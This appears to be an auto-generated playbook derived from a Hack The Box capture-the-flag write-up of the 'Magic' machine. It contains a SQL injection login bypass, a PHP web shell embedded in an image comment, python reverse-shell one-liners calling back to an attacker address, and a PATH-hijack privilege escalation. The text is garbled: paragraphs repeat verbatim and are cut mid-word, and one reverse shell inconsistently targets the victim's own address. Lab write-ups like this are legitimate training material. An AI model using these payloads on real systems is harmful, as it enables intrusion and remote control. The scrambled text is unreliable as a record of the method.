# MAGIC | Kaosam

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-58A3307FA63A882E`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Magic/kaosam-Magic.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Magic/kaosam-Magic.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Port scanning results: Going to visit port 80, a static website appears. By clicking on Login we have an access portal in front of us: After trying with a basic password guessing, a simple SQL injection takes us to the reserved area, entering the username and password fields: The reserved area provides the feature to upload images: If we take a test image, and insert code inside: Once renamed to immagine.php.jph and loaded, we have the possibility, by going on the path to view it, to obtain a reverse shell. So, in more detail, the path for uploaded images is images / uploads. In our case: If we run the following command, we have the shell, listening with our address on port 4444: With a litt

## Concept

Port scanning results: Going to visit port 80, a static website appears. By clicking on Login we have an access portal in front of us: After trying with a basic password guessing, a simple SQL injection takes us to the reserved area, entering the username and password fields: The reserved area provides the feature to upload images: If we take a test image, and insert code inside: Once renamed to immagine.php.jph and loaded, we have the possibility, by going on the path to view it, to obtain a reverse shell. So, in more detail, the path for uploaded images is images / uploads. In our case: If we run the following command, we have the shell, listening with our address on port 4444: With a litt

## Objective

Reproduce the documented solution for MAGIC | Kaosam and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- https://www.hackthebox.eu/home/users/profile/149676
- https://www.hackthebox.eu/home/users/profile/149676 (command 2)
- https://www.hackthebox.eu/home/users/profile/149676 (command 3)

## Tools

python, exiftool

## Phases

### analysis: https://www.hackthebox.eu/home/users/profile/149676

Port scanning results: Going to visit port 80, a static website appears. By clicking on Login we have an access portal in front of us: After trying with a basic password guessing, a simple SQL injection takes us to the reserved area, entering the username and password fields: The reserved area provides the feature to upload images: If we take a test image, and insert code inside: Once renamed to immagine.php.jph and loaded, we have the possibility, by going on the path to view it, to obtain a re

```bash
exiftool -comment='"; system($_GET['cmd']); ?>'
immagine.jpg
```

**Expected:** ' OR '1'='1
...
http://{target_ip}/images/uploads/immagine.php.jpg
...
http://{target_ip}/images/uploads/5.php.jpg?cmd=python3%20-
c%20%27import%20socket,subprocess,os;s=socket.socket(socket.AF_INET,socke
t.SOCK_STREAM);s.connect((%2210.10.14.241%22,4444));os.dup2(s.fileno(),0)
;%20os.dup2(s.fileno(),1);%20os.dup2(s.fileno(),2);p=subprocess.call([%22
/bin/sh%22,%22-i%22]);%27
...
chmod +x lshw
...
export PATH=/tmp:$PATH
...
sysinfo

### analysis: https://www.hackthebox.eu/home/users/profile/149676 (command 2)

Port scanning results: Going to visit port 80, a static website appears. By clicking on Login we have an access portal in front of us: After trying with a basic password guessing, a simple SQL injection takes us to the reserved area, entering the username and password fields: The reserved area provides the feature to upload images: If we take a test image, and insert code inside: Once renamed to immagine.php.jph and loaded, we have the possibility, by going on the path to view it, to obtain a re

```bash
echo "/bin/sh" > lshw
```

**Expected:** ' OR '1'='1
...
http://{target_ip}/images/uploads/immagine.php.jpg
...
http://{target_ip}/images/uploads/5.php.jpg?cmd=python3%20-
c%20%27import%20socket,subprocess,os;s=socket.socket(socket.AF_INET,socke
t.SOCK_STREAM);s.connect((%2210.10.14.241%22,4444));os.dup2(s.fileno(),0)
;%20os.dup2(s.fileno(),1);%20os.dup2(s.fileno(),2);p=subprocess.call([%22
/bin/sh%22,%22-i%22]);%27
...
chmod +x lshw
...
export PATH=/tmp:$PATH
...
sysinfo

### analysis: https://www.hackthebox.eu/home/users/profile/149676 (command 3)

Port scanning results: Going to visit port 80, a static website appears. By clicking on Login we have an access portal in front of us: After trying with a basic password guessing, a simple SQL injection takes us to the reserved area, entering the username and password fields: The reserved area provides the feature to upload images: If we take a test image, and insert code inside: Once renamed to immagine.php.jph and loaded, we have the possibility, by going on the path to view it, to obtain a re

```python
python3 -c 'import
socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s
.connect(("{target_ip}",6666));os.dup2(s.fileno(),0);
os.dup2(s.fileno(),1);
os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

**Expected:** ' OR '1'='1
...
http://{target_ip}/images/uploads/immagine.php.jpg
...
http://{target_ip}/images/uploads/5.php.jpg?cmd=python3%20-
c%20%27import%20socket,subprocess,os;s=socket.socket(socket.AF_INET,socke
t.SOCK_STREAM);s.connect((%2210.10.14.241%22,4444));os.dup2(s.fileno(),0)
;%20os.dup2(s.fileno(),1);%20os.dup2(s.fileno(),2);p=subprocess.call([%22
/bin/sh%22,%22-i%22]);%27
...
chmod +x lshw
...
export PATH=/tmp:$PATH
...
sysinfo

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Magic/kaosam-Magic.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Magic/kaosam-Magic.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
